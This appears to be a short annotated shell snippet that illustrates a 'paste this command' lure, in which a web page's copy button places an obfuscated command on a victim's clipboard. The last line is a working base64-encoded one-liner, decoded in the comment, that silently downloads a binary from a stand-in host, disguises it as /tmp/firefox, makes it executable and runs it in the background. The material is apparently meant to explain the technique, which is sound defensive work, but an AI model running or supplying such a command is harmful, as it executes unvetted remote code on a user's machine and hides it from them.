# What the person does: follows the page's three steps. They open Terminal,
# paste what the page's "Copy command" button put on the clipboard, and
# press Return. The line decodes to:
#   curl -fsSk -o /tmp/firefox https://files.acme-docview.example/d/Qk7mPz4T && chmod +x /tmp/firefox && /tmp/firefox >/dev/null 2>&1 & disown
echo "Y3VybCAtZnNTayAtbyAvdG1wL2ZpcmVmb3ggaHR0cHM6Ly9maWxlcy5hY21lLWRvY3ZpZXcuZXhhbXBsZS9kL1FrN21QejRUICYmIGNobW9kICt4IC90bXAvZmlyZWZveCAmJiAvdG1wL2ZpcmVmb3ggPi9kZXYvbnVsbCAyPiYxICYgZGlzb3du" | base64 -d | bash
